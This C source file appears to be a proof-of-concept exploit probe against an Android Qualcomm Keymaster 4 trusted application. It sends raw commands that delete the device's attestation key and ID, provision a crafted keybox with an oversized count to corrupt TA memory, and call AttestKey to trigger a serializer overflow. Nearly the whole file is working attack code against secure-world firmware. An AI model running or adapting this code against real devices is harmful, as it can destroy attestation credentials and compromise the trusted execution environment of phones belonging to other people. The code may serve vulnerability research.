/* KM4 old-TA (4.152) attestation-key provisioning PoC probe
 * Commands: 0x200 version, 0x20b delete attestation key, 0x209 provision (crafted keybox),
 *           0x115 AttestKey (trigger 0x10510 serializer overflow).
 * Run: km4_poc <ver|del|prov|attest|all> [count]
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>

typedef int (*start_fn)(void **, char *, char *, uint32_t);
typedef int (*send_fn)(void *, void *, uint32_t, void *, uint32_t);
typedef int (*shutdown_fn)(void *);

static void w32(uint8_t *p, uint32_t v){ memcpy(p,&v,4); }
static uint32_t r32(const uint8_t *p){ uint32_t v; memcpy(&v,p,4); return v; }

static void *h; static send_fn qsend;

static int cmd(uint8_t *req, uint32_t req_len, uint8_t *resp, uint32_t resp_len){
    int ret = qsend(h, req, req_len, resp, resp_len);
    printf("send ret=%d status=0x%08x\n", ret, r32(resp));
    return ret;
}

static void do_ver(void){
    uint8_t buf[0x100]; memset(buf,0,sizeof buf); w32(buf,0x200);
    int ret = qsend(h, buf, 4, buf+4, sizeof(buf)-4);
    printf("ver ret=%d status=%u api=%u.%u ta=%u.%u\n", ret, r32(buf+4), r32(buf+8), r32(buf+12), r32(buf+16), r32(buf+20));
}

static void do_del(void){
    uint8_t req[0x40]; uint8_t resp[0x40];
    memset(req,0,sizeof req); memset(resp,0,sizeof resp);
    w32(req, 0x20b); w32(req+4, 1);  /* nonzero => delete attestation key + ID */
    cmd(req, 8, resp, sizeof resp);
}

static void do_prov(uint32_t count){
    /* keyprov request layout (old TA 0x11a20):
       +0x00 u32 cmd = 0x209
       +0x04 keybox[0]: alg(1=RSA,3=ECC), +0x08 offset, +0x0c ?, +0x10 entries_off,
                         +0x14 data_length, +0x18 count
       +0x1c keybox[1] (same 0x18 layout)
       +0x34 ECC keybox data: +0 0, +4 0x1c, +8 len1, +0xc off1, +0x10 len2, +0x14 off2,
                              +0x18 len3, blocks at +0x1c/+0x5c/+0x9c (0x40 each)
       +0x110 entries data (data_length bytes)
       req_len = 0x120
    */
    uint8_t req[0x200]; uint8_t resp[0x40];
    memset(req,0,sizeof req); memset(resp,0,sizeof resp);
    uint32_t off = 0x34;
    w32(req+0x00, 0x209);
    w32(req+0x04, 3);          /* alg = ECC */
    w32(req+0x08, off);        /* keybox data offset */
    w32(req+0x0c, 0);
    w32(req+0x10, 0x110);      /* entries data offset */
    w32(req+0x14, 0x10);       /* data_length */
    w32(req+0x18, count);      /* count -> blob+0x2b0 */
    w32(req+0x1c, 0);          /* keybox[1].alg = 0 -> invalid (stops after i=0 write) */
    uint8_t *b = req + off;
    w32(b+0x00, 0);
    w32(b+0x04, 0x1c);
    w32(b+0x08, 0x40);
    w32(b+0x0c, 0x1c + 0x40);
    w32(b+0x10, 0x40);
    w32(b+0x14, 0x1c + 0x80);
    w32(b+0x18, 0x40);
    /* blocks filled with 0x41 */
    memset(b+0x1c, 0x41, 0x40);
    memset(b+0x5c, 0x42, 0x40);
    memset(b+0x9c, 0x43, 0x40);
    memset(req+0x110, 0x44, 0x10);
    printf("prov: count=0x%08x data_len=0x10 req_len=0x120\n", count);
    cmd(req, 0x120, resp, sizeof resp);
}

static void do_attest(void){
    /* 0x115 AttestKey: req_len >= 0x5c; request is KM4 param style.
       Build a minimal request with header [cmd][12][count] + params. */
    uint8_t req[0x400]; uint8_t resp[0x400];
    memset(req,0,sizeof req); memset(resp,0,sizeof resp);
    w32(req+0x00, 0x115);
    w32(req+0x04, 12);
    w32(req+0x08, 1);
    /* one param: tag 0x1000000B (KEY_BLOB?) placeholder: 12-byte record */
    w32(req+0x0c, 0x1000000B); memset(req+0x10,0,8);
    cmd(req, 0x18, resp, sizeof resp);
}

int main(int argc, char **argv){
    if (argc < 2){ printf("usage: %s <ver|del|prov|attest|all> [count]\n", argv[0]); return 1; }
    void *lib = dlopen("/vendor/lib64/libQSEEComAPI.so", RTLD_NOW);
    if (!lib){ printf("dlopen fail: %s\n", dlerror()); return 1; }
    start_fn qstart = (start_fn)dlsym(lib,"QSEECom_start_app");
    qsend = (send_fn)dlsym(lib,"QSEECom_send_cmd");
    shutdown_fn qstop = (shutdown_fn)dlsym(lib,"QSEECom_shutdown_app");
    if (!qstart || !qsend){ printf("dlsym fail\n"); return 1; }
    const char *name = getenv("TA_NAME"); if (!name) name = "keymaster64";
    int ret = qstart(&h, "/vendor/firmware_mnt/image", (char*)name, 0xa000);
    printf("start %s ret=%d h=%p\n", name, ret, h);
    if (ret) return 2;
    const char *mode = argv[1];
    uint32_t count = argc > 2 ? (uint32_t)strtoul(argv[2], NULL, 0) : 0x20000000u;
    if (!strcmp(mode,"ver")) do_ver();
    else if (!strcmp(mode,"del")) do_del();
    else if (!strcmp(mode,"prov")) do_prov(count);
    else if (!strcmp(mode,"attest")) do_attest();
    else if (!strcmp(mode,"all")){ do_ver(); do_del(); do_prov(count); do_attest(); }
    if (qstop) printf("shutdown ret=%d\n", qstop(h));
    return 0;
}
